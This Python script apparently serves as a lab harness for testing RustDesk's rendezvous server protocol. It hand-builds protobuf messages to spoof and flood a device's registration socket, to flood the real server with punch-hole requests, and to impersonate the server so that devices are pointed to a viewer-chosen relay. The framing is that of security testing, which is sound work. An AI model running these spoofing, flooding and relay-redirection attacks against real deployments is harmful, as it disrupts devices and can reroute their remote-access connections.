#!/usr/bin/env python3
"""Usage: python3 -I fake-hbbs.py spoof <device-ip> <device-port> <uuid-mismatch|punch-hole> [<viewer-ip>]
       python3 -I fake-hbbs.py flood <device-ip> <device-port> <count> <viewer-ip>
       python3 -I fake-hbbs.py serve <a|b|c|d|e|f|g|h|i|j|k> <viewer-ip> <relay-ip> <device-ip> <seconds>
       python3 -I fake-hbbs.py punch-flood <hbbs-ip> <device-id> <hbbs-key> <count>

spoof: sends ONE crafted RendezvousMessage datagram from this host (the viewer VM, never hbbs) to the device's registration socket.
flood: sends <count> datagrams (junk, a UUID_MISMATCH and a PunchHole in turn, each from this host) to the device's registration socket.
punch-flood: sends <count> PunchHoleRequest messages, one TCP connection each, for <device-id> to the REAL hbbs 21116 from this host (the viewer VM), which forwards a PunchHole to the device for each; prints the count only.
serve: stands in for hbbs on UDP and TCP 21116 of the relay VM (the real hbbs stopped) for at most <seconds>: acknowledges RegisterPeer (request_pk) and
RegisterPk (OK), then sends ONE crafted message to the device (the source address <device-ip> only: the viewer VM registers too) after its first RegisterPk, and prints the top-level field numbers of every message the device
sends back, never a value. Cases: a PunchHole (asymmetric, no udp port, no offer), b PunchHole with a v6 address, c PunchHole with an offer that does not
parse, d FetchLocalAddr, e PunchHole offering the viewer as relay, f RequestRelay naming the viewer as relay, g RequestRelay naming the relay VM, h and i FetchLocalAddr offering the viewer as relay, j the same PunchHole as a (the harness stops hbbr first, so the relay connection fails),
k answers the device's FIRST RegisterPk with 100 RegisterPkResponse UUID_MISMATCH datagrams (a hbbs that asks for an id change, 100 times) and every later RegisterPk with OK.
The field numbers come from rendezvous.proto of the hbb_common gitlink: RendezvousMessage register_peer = 6, register_peer_response = 7, punch_hole = 9,
fetch_local_addr = 12, local_addr = 13, register_pk = 15, register_pk_response = 16, request_relay = 18, relay_response = 19; PunchHole socket_addr = 1,
relay_server = 2, nat_type = 3 (ASYMMETRIC = 1), udp_port = 4, force_relay = 5, socket_addr_v6 = 7, webrtc_sdp_offer = 10; FetchLocalAddr socket_addr = 1,
relay_server = 2; RequestRelay uuid = 2, socket_addr = 3, relay_server = 4, secure = 5."""
import select
import socket
import sys
import time

UUID_MISMATCH = 2
ASYMMETRIC_SPOOF = 2
ASYMMETRIC = 1
RELAY_PORT = 21117
PEER_PORT = 21118
HBBS_PORT = 21116
MAX_PORT = 65535
MAX_SECONDS = 600
MAX_FLOOD = 100000
JUNK_LENGTH = 64
LINGER_SECONDS = 25
MAX_DATAGRAM = 65535
POLL_SECONDS = 1
MAX_TCP_CLIENTS = 16
MISMATCH_BURST = 100
MAX_FRAME = 65536
MAX_ONE_BYTE_FRAME = 64
CONNECT_SECONDS = 5
V6_VIEWER = "2001:db8::2"
UUID_TEXT = "6f1d2c3a-5b4e-4f60-8a7b-9c0d1e2f3a4b"
NO_OFFER = "no-offer-here"
USAGE = __doc__


def varint(value):
    out = bytearray()
    while value > 0x7F:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def field_varint(number, value):
    return varint(number << 3) + varint(value)


def field_bytes(number, payload):
    return varint((number << 3) | 2) + varint(len(payload)) + payload


def mangle_v4(address, port):
    octets = bytes(int(part) for part in address.split("."))
    packed = (int.from_bytes(octets, "little") << 49) | port
    raw = packed.to_bytes(16, "little")
    return raw.rstrip(b"\x00")


def mangle_v6(address, port):
    return socket.inet_pton(socket.AF_INET6, address) + port.to_bytes(2, "little")


def read_varint(data, offset):
    value = 0
    shift = 0
    while offset < len(data) and shift < 64:
        byte = data[offset]
        offset += 1
        value |= (byte & 0x7F) << shift
        if not byte & 0x80:
            return value, offset
        shift += 7
    return None, offset


def top_level_fields(data):
    fields = []
    offset = 0
    while offset < len(data) and len(fields) < 8:
        tag, offset = read_varint(data, offset)
        if tag is None:
            break
        wire = tag & 7
        fields.append(tag >> 3)
        if wire == 2:
            length, offset = read_varint(data, offset)
            if length is None:
                break
            offset += length
        elif wire == 0:
            _, offset = read_varint(data, offset)
        else:
            break
    return fields


def uuid_mismatch():
    return field_bytes(16, field_varint(1, UUID_MISMATCH)), [16]


def punch_hole(viewer):
    body = field_bytes(1, mangle_v4(viewer, PEER_PORT)) + field_bytes(2, f"{viewer}:{RELAY_PORT}".encode())
    body += field_varint(3, ASYMMETRIC_SPOOF) + field_varint(5, 1)
    return field_bytes(9, body), [9, 1, 2, 3, 5]


def served_punch(viewer, relay, extra, relay_host):
    body = field_bytes(1, mangle_v4(viewer, PEER_PORT)) + field_bytes(2, f"{relay_host}:{RELAY_PORT}".encode()) + field_varint(3, ASYMMETRIC) + extra
    return field_bytes(9, body)


def served_message(case, viewer, relay):
    if case in ("a", "j"):
        return served_punch(viewer, relay, b"", relay)
    if case == "b":
        return served_punch(viewer, relay, field_bytes(7, mangle_v6(V6_VIEWER, PEER_PORT)), relay)
    if case == "c":
        return served_punch(viewer, relay, field_bytes(10, NO_OFFER.encode()), relay)
    if case == "d":
        return field_bytes(12, field_bytes(1, mangle_v4(viewer, PEER_PORT)) + field_bytes(2, f"{relay}:{RELAY_PORT}".encode()))
    if case == "e":
        return served_punch(viewer, relay, b"", viewer)
    if case in ("h", "i"):
        return field_bytes(12, field_bytes(1, mangle_v4(viewer, PEER_PORT)) + field_bytes(2, f"{viewer}:{RELAY_PORT}".encode()))
    host = viewer if case == "f" else relay
    body = field_bytes(2, UUID_TEXT.encode()) + field_bytes(3, mangle_v4(viewer, PEER_PORT)) + field_bytes(4, f"{host}:{RELAY_PORT}".encode())
    return field_bytes(18, body + field_varint(5, 1))


def punch_hole_request(device_id, key):
    body = field_bytes(1, device_id.encode()) + field_varint(2, ASYMMETRIC) + field_bytes(3, key.encode())
    return field_bytes(8, body)


def frame(payload):
    if len(payload) < MAX_ONE_BYTE_FRAME:
        return bytes([len(payload) << 2]) + payload
    return ((len(payload) << 2) | 1).to_bytes(2, "little") + payload


def punch_flood(argv):
    hbbs, device_id, key, count = argv[2], argv[3], argv[4], int(argv[5])
    if not 0 < count <= MAX_FLOOD:
        sys.stderr.write("count out of range\n")
        return 2
    framed = frame(punch_hole_request(device_id, key))
    sent = 0
    for _ in range(count):
        try:
            with socket.create_connection((hbbs, HBBS_PORT), timeout=POLL_SECONDS * CONNECT_SECONDS) as sock:
                sock.sendall(framed)
            sent += 1
        except OSError:
            sys.stderr.write("connection to hbbs failed\n")
    sys.stdout.write(f"sent {sent} of {count} punch hole requests\n")
    return 0


def frame_payload(buffer):
    if not buffer:
        return None, 0
    header = (buffer[0] & 3) + 1
    if len(buffer) < header:
        return None, 0
    length = int.from_bytes(buffer[:header], "little") >> 2
    if length > MAX_FRAME or len(buffer) < header + length:
        return None, 0
    return buffer[header:header + length], header + length


def report(prefix, payload):
    sys.stdout.write(f"{prefix} recv fields {top_level_fields(payload)}\n")
    sys.stdout.flush()


def answer_udp(udp, state, case, viewer, relay, device):
    data, peer = udp.recvfrom(MAX_DATAGRAM)
    report("udp", data)
    fields = top_level_fields(data)
    if fields == [6]:
        udp.sendto(field_bytes(7, field_varint(2, 1)), peer)
    elif fields == [15] and case == "k" and not state["sent"] and peer[0] == device:
        for _ in range(MISMATCH_BURST):
            udp.sendto(uuid_mismatch()[0], peer)
        state["sent"] = True
        state["end"] = time.monotonic() + LINGER_SECONDS
        sys.stdout.write(f"sent {case}: {MISMATCH_BURST} UUID_MISMATCH datagrams\n")
        sys.stdout.flush()
    elif fields == [15]:
        udp.sendto(field_bytes(16, b""), peer)
        if case != "k" and not state["sent"] and peer[0] == device:
            payload = served_message(case, viewer, relay)
            udp.sendto(payload, peer)
            state["sent"] = True
            state["end"] = time.monotonic() + LINGER_SECONDS
            sys.stdout.write(f"sent {case}: {len(payload)} bytes\n")
            sys.stdout.flush()


def read_tcp(connection):
    buffer = b""
    connection.settimeout(POLL_SECONDS)
    for _ in range(MAX_TCP_CLIENTS):
        try:
            chunk = connection.recv(MAX_FRAME)
        except OSError:
            chunk = b""
        buffer += chunk
        payload, used = frame_payload(buffer)
        if payload is not None:
            report("tcp", payload)
            buffer = buffer[used:]
        if not chunk:
            break
    connection.close()


def serve(case, viewer, relay, device, seconds):
    deadline = time.monotonic() + seconds
    state = {"sent": False, "end": deadline}
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as udp, socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        udp.bind(("0.0.0.0", HBBS_PORT))
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind(("0.0.0.0", HBBS_PORT))
        listener.listen(MAX_TCP_CLIENTS)
        sys.stdout.write("serving\n")
        sys.stdout.flush()
        while time.monotonic() < min(deadline, state["end"]):
            ready, _, _ = select.select([udp, listener], [], [], POLL_SECONDS)
            if udp in ready:
                answer_udp(udp, state, case, viewer, relay, device)
            if listener in ready:
                connection, _ = listener.accept()
                read_tcp(connection)
    sys.stdout.write("done\n")
    sys.stdout.flush()
    return 0


def spoof(argv):
    device, port, case = argv[2], int(argv[3]), argv[4]
    if not 0 < port <= MAX_PORT:
        sys.stderr.write("port out of range\n")
        return 2
    viewer = argv[5] if len(argv) > 5 else "0.0.0.0"
    payload, fields = uuid_mismatch() if case == "uuid-mismatch" else punch_hole(viewer)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.sendto(payload, (device, port))
    sys.stdout.write(f"sent {case}: {len(payload)} bytes, fields {fields}\n")
    return 0


def flood(argv):
    device, port, count, viewer = argv[2], int(argv[3]), int(argv[4]), argv[5]
    if not 0 < port <= MAX_PORT or not 0 < count <= MAX_FLOOD:
        sys.stderr.write("port or count out of range\n")
        return 2
    payloads = [bytes(range(JUNK_LENGTH)), uuid_mismatch()[0], punch_hole(viewer)[0]]
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        for number in range(count):
            sock.sendto(payloads[number % len(payloads)], (device, port))
    sys.stdout.write(f"sent {count} datagrams\n")
    return 0


def main(argv):
    if len(argv) >= 5 and argv[1] == "spoof" and argv[4] in ("uuid-mismatch", "punch-hole"):
        return spoof(argv)
    if len(argv) == 6 and argv[1] == "flood":
        return flood(argv)
    if len(argv) == 6 and argv[1] == "punch-flood":
        return punch_flood(argv)
    if len(argv) == 7 and argv[1] == "serve" and argv[2] in "abcdefghijk" and len(argv[2]) == 1 and 0 < int(argv[6]) <= MAX_SECONDS:
        return serve(argv[2], argv[3], argv[4], argv[5], int(argv[6]))
    sys.stderr.write(USAGE + "\n")
    return 2


sys.exit(main(sys.argv))
